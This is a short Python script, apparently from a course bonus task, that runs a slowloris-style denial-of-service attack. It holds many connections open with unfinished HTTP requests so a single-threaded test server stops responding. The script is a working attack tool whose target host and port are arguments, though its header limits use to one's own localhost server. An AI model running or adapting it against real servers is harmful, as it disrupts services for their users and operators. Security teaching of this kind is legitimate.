#!/usr/bin/env python3
# crash_webserver.py - BONUS (same idea as crash_webserver.cpp, no compiler needed).
#
# AUTHORISED USE ONLY: run against YOUR OWN server on localhost for the bonus task.
#
# It opens many connections to the single-threaded web/daytime server and sends a
# partial HTTP request that never ends. The server blocks ~5 s per connection in
# read_head(), so it cannot serve real browser requests => denial of service.
#
# Usage:  python crash_webserver.py [HOST] [PORT] [CONNECTIONS]
import socket, sys, time

host  = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port  = int(sys.argv[2]) if len(sys.argv) > 2 else 8080
conns = int(sys.argv[3]) if len(sys.argv) > 3 else 50

held = []
print(f"Opening {conns} slow connections to {host}:{port} ...")
for i in range(conns):
    try:
        s = socket.create_connection((host, port), timeout=3)
        s.sendall(b"GET / HTTP/1.0\r\n")   # partial: no final blank line
        held.append(s)
        print(f"  held connection {i+1}")
    except OSError as e:
        print(f"  connect {i+1} refused: {e}")
    time.sleep(0.05)

print(f"Holding {len(held)} connections. Try http://{host}:{port}/ now - it hangs/refuses.")
input("Press Enter to release and exit.\n")
for s in held:
    s.close()
